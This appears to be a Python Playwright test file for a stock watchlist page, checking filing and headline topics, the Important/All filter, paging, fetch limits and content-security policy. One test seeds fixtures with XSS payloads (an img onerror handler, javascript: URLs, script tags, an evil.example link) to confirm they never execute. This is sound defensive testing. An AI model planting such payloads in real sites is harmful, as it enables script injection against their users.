        wait_until(page, "!document.querySelector('#work button.older') || !document.querySelector('#work button.older').disabled")


def switch_state(page, scope="#work"):
    return {b.inner_text(): b.get_attribute("aria-pressed") for b in page.locator(scope + " .imp-sw button").all()}


# ----- the rules, run by the page itself ---------------------------------------------------------------------------------------

def test_the_page_gives_every_filing_and_headline_the_same_topic_as_the_python_rules(open_page):
    def seed(be):
        for i, (cat, title, detail, _e) in enumerate(ANNOUNCEMENTS):
            be.anns.append(ann_row(3000 + i, "DEMOTEXT", f"{title} [{i}]", cat or None, 1 + i * 0.1, detail))
        for i, (title, snippet, _e) in enumerate(HEADLINES):
            be.news.append({"id": 3000 + i, "ticker": "DEMOTEXT", "outlet": "Demo Wire", "title": f"{title} [{i}]", "snippet": snippet, "url": None, "published_at": wb._iso(0.5 + i * 0.01)})
    page, be = open_page(setup=seed)
    open_company(page, "DEMOTEXT")
    show_all(page)
    load_everything(page)
    got = {r[2]: r[1] for r in cat_rows(page)}
    assert len(got) == len(ANNOUNCEMENTS) + len(HEADLINES), "every row is listed, once"
    for i, (cat, title, detail, expected) in enumerate(ANNOUNCEMENTS):
        assert got[f"{title} [{i}]"] == wt.LABELS[wt.topic_for_announcement(cat, f"{title} [{i}]", detail)] == wt.LABELS[expected], (cat, title)
    for i, (title, snippet, expected) in enumerate(HEADLINES):
        assert got[f"{title} [{i}]"] == wt.LABELS[wt.topic_for_headline(f"{title} [{i}]", snippet)] == wt.LABELS[expected], title
    page.click("#work .imp-sw button:has-text('Important')")
    load_everything(page)
    want = sum(wt.is_important(e) for *_, e in ANNOUNCEMENTS) + sum(wt.is_important(e) for *_, e in HEADLINES)
    assert len(cat_rows(page)) == want and all(r[1] != "Routine" and r[1] != "News" for r in cat_rows(page))
    assert page.problems == []


def test_credit_rating_and_exchange_clarification_are_important_and_a_concall_schedule_is_not(open_page):
    """Adjustment A, in plain terms."""
    def seed(be):
        be.anns += [ann_row(3101, "DEMOTEXT", "Demo Textiles: rating action", "Credit Rating", 10),
                    ann_row(3102, "DEMOTEXT", "Demo Textiles: reply to the exchange", "Price Movement", 20),
                    ann_row(3103, "DEMOTEXT", "Demo Textiles: transcript of the earnings call", "Analysts/Institutional Investor Meet/Con. Call Updates", 30),
                    ann_row(3104, "DEMOTEXT", "Demo Textiles: schedule of analyst meet", "Analysts/Institutional Investor Meet/Con. Call Updates", 40),
                    ann_row(3105, "DEMOTEXT", "Demo Textiles: investor presentation", "Investor Presentation", 50)]
    page, _ = open_page(setup=seed)
    open_company(page, "DEMOTEXT")
    assert cat_rows(page) == [["NSE filing", "Credit rating", "Demo Textiles: rating action"], ["NSE filing", "Exchange clarification", "Demo Textiles: reply to the exchange"],
                              ["NSE filing", "Concall and presentation", "Demo Textiles: transcript of the earnings call"], ["NSE filing", "Concall and presentation", "Demo Textiles: investor presentation"]]
    show_all(page)
    assert ["NSE filing", "Routine", "Demo Textiles: schedule of analyst meet"] in cat_rows(page) and len(cat_rows(page)) == 5
    assert page.problems == []


# ----- Important | All ----------------------------------------------------------------------------------------------------------

def routine_today(be):
    be.anns.append(ann_row(3200, "DEMOTEXT", "Demo Textiles: trading window closure", "Trading Window", 100))


def test_important_is_the_default_both_counts_are_shown_and_the_choice_is_remembered_on_this_device(open_page):
    page, _ = open_page(setup=routine_today)
    assert switch_state(page) == {"Important5": "true", "All6": "false"}, "both counts are always visible"
    assert "2 of 10 stocks have an important filing or headline in the last 24 hours" in page.inner_text(".digest")
    assert page.locator("#rail-list li.row:has-text('DEMOTEXT') .dot.on").count() == 0 and row(page, "DEMOFORGE").locator(".dot.on").count() == 1
    assert page.locator(".chip", has_text="Filings").inner_text().replace("\n", "") == "Filings2"
    page.click("#work .imp-sw button:has-text('All')")
    assert switch_state(page) == {"Important5": "false", "All6": "true"}
    assert "3 of 10 stocks have a filing or headline in the last 24 hours" in page.inner_text(".digest")
    assert page.locator("#rail-list li.row:has-text('DEMOTEXT') .dot.on").count() == 1, "the rail dot follows the same choice"
    assert page.locator(".chip", has_text="Filings").inner_text().replace("\n", "") == "Filings3"
    import json as _json
    assert _json.loads(page.evaluate("localStorage.getItem('nuvont.wl.prefs')"))["imp"] is False
    assert sorted(page.evaluate("Object.keys(localStorage)")) == ["nuvont.wl.prefs", "nuvont.wl.session"], "no new storage key"
    page.reload()
    page.wait_for_selector("#app:not([hidden])")
    page.wait_for_selector("#work .imp-sw")
    assert switch_state(page) == {"Important5": "false", "All6": "true"}, "remembered after a reload"
    # the company view shares the same choice
    open_company(page, "DEMOFORGE")
    assert switch_state(page) == {"Important3": "false", "All3": "true"} or switch_state(page)["All" + str(len(cat_rows(page)))] == "true"
    page.click("#work .imp-sw button:has-text('Important')")
    page.click("#work .back, .wtabs button:has-text('Desk Overview')") if page.locator("#work .back:visible").count() else page.click(".wtabs button:has-text('Desk Overview')")
    assert switch_state(page)["Important5"] == "true"
    # another device (a new browser profile) starts at the default
    page2, _ = open_page(setup=routine_today)
    assert switch_state(page2)["Important5"] == "true"
    assert page.problems == [] and page2.problems == []


def test_under_important_the_overview_line_is_the_newest_important_item_and_under_all_it_is_the_brief(open_page):
    page, _ = open_page(setup=routine_today)
    text = page.locator("#work .card", has_text="Demo Textiles").inner_text()
    assert "Nothing important in the last 3 days." in text and "trading window closure" not in text, "a routine filing is not put on the card in place of an important one"
    page.click("#work .imp-sw button:has-text('All')")
    text = page.locator("#work .card", has_text="Demo Textiles").inner_text()
    assert "Demo Textiles: trading window closure" in text and "1 Dec 2026 · Routine · NSE filing" in text, "under All the newest filing is the line when there is no brief"
    assert page.locator("#work .card", has_text="Demo Textiles").locator(".c-h .tag").inner_text() == "Routine", "and the pill names that filing's own topic"
    forge = page.locator("#work .card", has_text="Demo Forge").inner_text()
    assert "The board noted new orders of Rs 120 Cr" in forge
    page.click("#work .imp-sw button:has-text('Important')")
    green = page.locator("#work .card", has_text="Demo Green Energy").inner_text()
    assert "Nothing important in the last 3 days." in green, "one routine headline is stored, so it is not 'nothing at all'"
    page.click("#work .imp-sw button:has-text('All')")
    assert "Headlines only, no filings in the last 3 days." in page.locator("#work .card", has_text="Demo Green Energy").inner_text()
    assert page.problems == []


# ----- the Catalysts feed -------------------------------------------------------------------------------------------------------

def test_the_feed_has_source_chips_with_counts_that_follow_important_or_all_and_filter_the_rows(open_page):
    page, _ = open_page()
    open_company(page, "DEMOFORGE")
    chips = lambda: [c.inner_text().replace("\n", "") for c in page.locator("#work .panel:has(h2:text-is('Catalysts')) .chip").all()]   # noqa: E731
    assert chips() == ["All sources6", "NSE filings1", "BSE filings1", "News1", "Block deals3"]
    assert switch_state(page) == {"Important6": "true", "All15": "false"}
    page.click(".chip:has-text('Block deals')")
    assert [r[0] for r in cat_rows(page)] == ["Block deal"] * 3
    show_all(page)
    assert chips() == ["All sources15", "NSE filings1", "BSE filings1", "News1", "Block deals12"] and page.locator("#work .panel:has(h2:text-is('Catalysts')) .chip[aria-pressed=true]").inner_text().startswith("Block deals")
    assert len(cat_rows(page)) == 12, "the chosen source stays chosen when the switch changes"
    page.click(".chip:has-text('News')")
    assert cat_rows(page) == [["News · Demo Business Wire", "Orders and capex", "Demo Forge adds capacity at its second plant"]]
    page.click(".chip:has-text('All sources')")
    assert len(cat_rows(page)) == 15
    assert page.problems == []


def test_a_company_with_nothing_important_says_so_and_offers_all_and_one_with_nothing_at_all_says_that(open_page):
    def seed(be):
        be.anns.append(ann_row(3300, "DEMOTEXT", "Demo Textiles: trading window closure", "Trading Window", 100))
        be.news.append({"id": 3300, "ticker": "DEMOTEXT", "outlet": "Demo Wire", "title": "Demo Textiles shares trade in a narrow range", "snippet": "", "url": "https://example.com/a", "published_at": wb._iso(200)})
    page, _ = open_page(setup=seed)
    open_company(page, "DEMOTEXT")
    assert switch_state(page) == {"Important0": "true", "All2": "false"}
    assert "Nothing important in what is loaded for this stock. 2 routine items are under All." in page.inner_text("#work")
    page.click("#work button:has-text('Show all')")
    assert switch_state(page)["All2"] == "true" and [r[1] for r in cat_rows(page)] == ["Routine", "News"]
    open_company(page, "DEMOCHEM")
    assert "No filings, headlines or block deals are stored for this stock yet." in page.inner_text("#work") and page.locator(".cat-feed").count() == 0
    assert page.problems == []


def test_older_filings_never_leave_a_gap_a_headline_older_than_the_loaded_filings_waits_until_they_are_loaded(open_page):
    """41 filings, so the first page of 40 does not reach the oldest; the one older headline must not appear above that gap."""
    def seed(be):
        be.anns += [ann_row(3400 + i, "DEMOTEXT", f"Demo Textiles: order number {i}", "Bagging/Receiving of orders/contracts", 10 + i * 10) for i in range(41)]
        be.news.append({"id": 3400, "ticker": "DEMOTEXT", "outlet": "Demo Wire", "title": "Demo Textiles wins a contract", "snippet": "", "url": "https://example.com/c", "published_at": wb._iso(405)})
    page, be = open_page(setup=seed)
    open_company(page, "DEMOTEXT")
    page.click("#work button.older") if page.locator("#work button.older").inner_text() == "Show more" else None
    assert page.locator(".cat-feed li").count() == 40 and "Demo Textiles wins a contract" not in page.inner_text("#work")
    assert "Showing filings and headlines back to" in page.inner_text("#work") and page.locator(".chip", has_text="News").count() == 0, "the headline is held back, not lost"
    page.click("#work button.older")
    wait_until(page, "document.querySelectorAll('.cat-feed li').length >= 30 && !document.querySelector('#work button.older:disabled')")
    load_everything(page)
    titles = [r[2] for r in cat_rows(page)]
    assert len(titles) == 42 and titles.index("Demo Textiles wins a contract") == titles.index("Demo Textiles: order number 39") + 1, "it falls between the filings either side of it"
    assert "Showing filings and headlines back to" not in page.inner_text("#work")
    assert [r["query"]["offset"] for r in reqs(be, "GET", "/announcements") if r["query"].get("ticker") == "eq.DEMOTEXT"] == ["0", "40"]
    assert page.problems == []


# ----- a limit of 1,000 filings on the overview ---------------------------------------------------------------------------------

def flood(filings=0, headlines=0):
    def seed(be):
        be.anns += [ann_row(10_000 + i, "DEMOTEXT", f"Demo Textiles: notice {i}", "Trading Window", 5 + i * 0.05) for i in range(filings)]
        be.news += [{"id": 10_000 + i, "ticker": "DEMOTEXT", "outlet": "Demo Wire", "title": f"Demo Textiles headline {i}", "snippet": "", "url": None, "published_at": wb._iso(5 + i * 0.05)} for i in range(headlines)]
    return seed


def test_the_overview_asks_for_up_to_1000_filings_and_says_so_when_it_is_cut_off(open_page):
    page, be = open_page(setup=flood(filings=1005))
    first = [r for r in reqs(be, "GET", "/announcements") if r["query"]["ticker"].startswith("in.(")][0]["query"]
    assert first["limit"] == "1000" and first["order"] == "published_at.desc"
    assert [r for r in reqs(be, "GET", "/news_items") if r["query"]["ticker"].startswith("in.(")][0]["query"]["limit"] == "500", "headlines keep their own limit"
    note = page.inner_text(".cap-note")
    assert note == "Showing the latest 1,000 filings from the last 3 days for these stocks, so some counts here may be lower than the full total. Open a company to see all of its filings and headlines."
    open_company(page, "DEMOTEXT")
    assert page.locator(".cap-note").count() == 0, "the note belongs to the overview"
    assert page.problems == []


def test_the_note_names_both_limits_when_both_are_reached_and_is_absent_when_neither_is(open_page):
    page, _ = open_page(setup=lambda be: (flood(filings=1000, headlines=505)(be)))
    assert "Showing the latest 1,000 filings and the latest 500 headlines from the last 3 days" in page.inner_text(".cap-note")
    page2, _ = open_page()
    assert page2.locator(".cap-note").count() == 0
    page3, _ = open_page(setup=flood(filings=990))
    assert page3.locator(".cap-note").count() == 0, "995 filings (990 and the five demo ones) are under the limit, so nothing was cut off"
    assert page.problems == [] and page2.problems == [] and page3.problems == []


# ----- Adjustment B: lighter reading of briefs ----------------------------------------------------------------------------------

def test_the_overview_never_fetches_the_long_source_list_and_the_company_view_fetches_it_for_one_brief(open_page):
    page, be = open_page()
    briefs = [r["query"] for r in reqs(be, "GET", "/stock_briefs")]
    assert len(briefs) == 1 and briefs[0]["select"] == "ticker,brief_date,catalyst_tag,bullets,updated_at" and "sources_json" not in briefs[0]["select"]
    open_company(page, "DEMOFORGE")
    one = [r["query"] for r in reqs(be, "GET", "/stock_briefs")][-1]
    assert one["ticker"] == "eq.DEMOFORGE" and one["limit"] == "1" and "sources_json" in one["select"]
    assert page.locator(".brief details.bc-drawer .src a").count() == 4 and page.locator(".brief a.bc-src").count() == 4, "the sources arrive with the company"
    assert page.problems == []


def test_a_poll_asks_only_for_briefs_changed_after_the_newest_one_held_and_never_refetches_the_long_list(open_page):
    page, be = open_page()
    newest = max(b["updated_at"] for b in be.briefs)
    n = len(be.log)
    page.evaluate("document.dispatchEvent(new Event('visibilitychange'))")
    wait_until(page, "true")
    page.wait_for_timeout(400)
    quiet = [r for r in be.log[n:] if r["path"].endswith("/stock_briefs")]
    assert len(quiet) == 1, "one small question a poll, whether or not anything new arrived"
    q = quiet[0]["query"]
    assert q["updated_at"] == "gt." + newest and q["order"] == "updated_at.asc" and q["limit"] == "200" and q["brief_date"].startswith("gte.2026-11-21")
    assert q["select"] == "ticker,brief_date,catalyst_tag,bullets,updated_at"
    assert len([r for r in be.log[n:] if r["path"].endswith("/stock_briefs") and r["query"].get("limit") == "600"]) == 0
    # a brief rewritten since: the card shows it, and the next poll asks after it
    page.click("#work .imp-sw button:has-text('All')")
    be.briefs[0]["bullets"][0]["t"] = "Demo: the rewritten first line."
    be.briefs[0]["updated_at"] = wb._iso(1)
    n = len(be.log)
    page.evaluate("document.dispatchEvent(new Event('visibilitychange'))")
    wait_until(page, "document.querySelector('#work').innerText.includes('Demo: the rewritten first line.')")
    page.evaluate("document.dispatchEvent(new Event('visibilitychange'))")
    page.wait_for_timeout(400)
    asked = [r["query"]["updated_at"] for r in be.log[n:] if r["path"].endswith("/stock_briefs")]
    assert asked[0] == "gt." + newest and asked[-1] == "gt." + wb._iso(1)
    assert page.problems == []


def test_an_older_brief_that_arrives_later_does_not_replace_a_newer_one(open_page):
    page, be = open_page()
    page.click("#work .imp-sw button:has-text('All')")
    be.briefs.append({"ticker": "DEMOFORGE", "brief_date": "2026-11-25", "catalyst_tag": "Corporate Action", "bullets": [{"t": "Demo: an older brief.", "c": []}], "sources_json": [], "updated_at": wb._iso(2)})
    page.evaluate("document.dispatchEvent(new Event('visibilitychange'))")
    page.wait_for_timeout(500)
    text = page.locator("#work .card", has_text="Demo Forge").inner_text()
    assert "The board noted new orders" in text and "an older brief" not in text and "Order Win" in text
    assert page.problems == []


# ----- hostile inputs, vocabulary, and the policy --------------------------------------------------------------------------------

def test_odd_and_hostile_filing_and_headline_values_never_break_the_feed_or_run(open_page):
    hostile = '<img src=x onerror="window.__pwned=1">'

    def poison(be):
        rows = [{"id": 7001, "category": {"a": 1}, "title": hostile, "detail": hostile * 3, "pdf_url": "javascript:alert(1)", "published_at": wb._iso(5)},
                {"id": 7002, "category": ["x"], "title": None, "detail": 12345, "pdf_url": "https://evil.example/a.pdf", "published_at": "not a date"},
                {"id": 7003, "category": hostile, "title": "Bagging/Receiving", "detail": None, "pdf_url": 42, "published_at": None},
                {"id": 7004, "category": "Credit Rating" * 300, "title": "x" * 5000, "detail": "y" * 5000, "pdf_url": "https://www.bseindia.com/x.pdf?a=<script>", "published_at": wb._iso(6)},
                {"id": 7005, "category": True, "title": 0, "detail": False, "pdf_url": "", "published_at": wb._iso(7)}]
        be.anns += [{"ticker": "DEMOTEXT", "source": "weird", **r} for r in rows]
        be.news += [{"id": 7001, "ticker": "DEMOTEXT", "outlet": hostile, "title": hostile, "snippet": {"x": 1}, "url": "javascript:alert(2)", "published_at": wb._iso(8)},
                    {"id": 7002, "ticker": "DEMOTEXT", "outlet": None, "title": None, "snippet": None, "url": 5, "published_at": "?"},
                    {"id": 7003, "ticker": "DEMOTEXT", "outlet": "o" * 500, "title": "Demo Textiles bags an order", "snippet": "s" * 5000, "url": "https://example.com/" + "z" * 300, "published_at": wb._iso(9)}]
    page, _ = open_page(setup=poison)
    page.wait_for_timeout(200)
    open_company(page, "DEMOTEXT")
    show_all(page)
    load_everything(page)
    assert page.evaluate("window.__pwned") is None and page.locator("#work img, #work script, #rail img").count() == 0
    assert hostile in page.inner_text("#work"), "shown as the characters it is made of"
    assert all(a.get_attribute("href").startswith("https://") for a in page.locator("#work .cat-feed a").all())
    assert page.locator("#work .cat-feed a.pdf").count() == 1, "only the real exchange file is linked"
    assert page.locator("#work .cat-feed a.ttl[href^='https://example.com/']").count() == 1 and "Announcement" in page.inner_text("#work .cat-feed") and "Headline" in page.inner_text("#work .cat-feed")
    assert page.evaluate("document.documentElement.scrollWidth <= window.innerWidth"), "a 5,000-character title does not widen the page"
    page.click("#work .imp-sw button:has-text('Important')")
    page.click(".wtabs button:has-text('Desk Overview')")
    assert page.locator("#work .card").count() == 10 and page.problems == []


def test_the_new_wording_is_information_only_and_never_speaks_in_lakhs_or_advice(open_page):
    page, _ = open_page()
    texts = [page.inner_text("#work")]
    open_company(page, "DEMOFORGE")
    show_all(page)
    texts.append(page.inner_text("#work"))
    text = " ".join(texts).lower() + " " + " ".join(wt.LABELS.values()).lower()
    for word in ("recommend", "advice", "target", "strong", "weak", "beat", "outperform", "underperform", "lakh", "thousand", "buy now", "sell now"):
        assert not re.search(r"\b" + word, text), word
    assert not re.search(r"\brecord\b", text.replace("record date", "")), "no 'record' claims"
    assert "information only" in text and "reading aid" in text


def test_the_rules_travel_in_the_data_block_never_in_the_script_and_the_policy_hash_still_matches(tmp_path):
    import json as _json
    html = built(tmp_path)
    cfg = _json.loads(re.search(r'<script type="application/json" id="cfg">(.*?)</script>', html, re.S).group(1).replace("<\\/", "</"))
    assert set(cfg) == {"url", "key", "rules"} and cfg["rules"] == wt.page_config()
    code = script_of(html)
    assert "receiving of orders" not in code.lower() and "integrated filing" not in code.lower(), "the patterns live once, in watchlist_topics.py"
    assert len(re.findall(r"<script>", html)) == 1 and "</script" not in _json.dumps(cfg)
    digest = "sha256-" + base64.b64encode(hashlib.sha256(code.encode()).digest()).decode()
    assert csp_of(html)["script-src"] == f"'{digest}'"
    assert not re.search(r"innerHTML|outerHTML|insertAdjacentHTML|eval\(|new Function", code)
